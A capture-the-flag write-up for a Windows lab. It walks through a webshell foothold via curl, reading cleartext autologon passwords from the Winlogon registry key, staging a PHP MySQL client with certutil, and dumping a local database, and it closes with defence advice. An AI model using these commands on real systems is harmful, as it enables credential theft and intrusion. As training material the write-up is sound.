# Staged (Easy) - Windows web -> registry autologon -> internal MySQL

**HackSmarter lab:** https://www.hacksmarter.org/courses/5e8ff30a-d814-42c4-9b88-2f66f2592a8a/take

> **Chain:** an upload/exec flaw drops a PHP webshell (running as the web user `j.smith`) -> read Winlogon autologon credentials from the registry (`p.richardson`) -> stage a small PHP MySQL client onto the box (base64 + `certutil`) -> reach the localhost-only MySQL instance -> read the final config table -> flag.
> Credentials and the flag rotate per deployment and are redacted.

## Webshell foothold
```
$ curl 'http://$T/hacksmarter/shell.php?cmd=whoami'     # -> <host>\j.smith (web service user)
```

## Autologon credentials from the registry
Windows Autologon stores the password in cleartext under Winlogon. As the web user, read it:
```
cmd> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
     DefaultUserName  p.richardson
     DefaultPassword  <autologon-pw>
```
(An alternative local privesc route the lab also allows is `SeImpersonate` -> a potato -> SYSTEM; the
autologon credential is the quieter path and is what the next stage needs.)

## Reach the localhost-only MySQL
MySQL is bound to localhost, so run the client ON the box. Transfer a tiny PHP MySQL connector by
base64-encoding it and rebuilding it on the target with `certutil` (no inbound port needed):
```
# attacker: base64 the connector; target:
cmd> certutil -decode q.b64 q.php
cmd> php q.php     # connects to 127.0.0.1 as the app DB user, dumps hacksmarter_db.final_config
```
The `final_config` row in `hacksmarter_db` holds the flag `FLAG{<redacted>}`.

## Why it works
- A webshell is arbitrary code as the web user - the usual first domino from an upload/exec flaw.
- **Autologon stores `DefaultPassword` in cleartext in the registry**, readable by any local account;
  it is a classic local-credential windfall.
- A localhost-bound database is not protected from a local foothold; "internal only" is not an auth
  control. `certutil` is a trusted LOLBin for file staging when you cannot open a port.

## Defence
- Lock down uploads / fix the exec flaw; run PHP as a minimal user with no registry-read beyond need.
- Do not use Autologon on servers; if unavoidable, use `LsaStorePrivateData` (encrypted) not
  `DefaultPassword`, and restrict registry read.
- Require authentication on the database even on localhost; least-privilege DB user; monitor
  `certutil -decode` as a staging indicator.
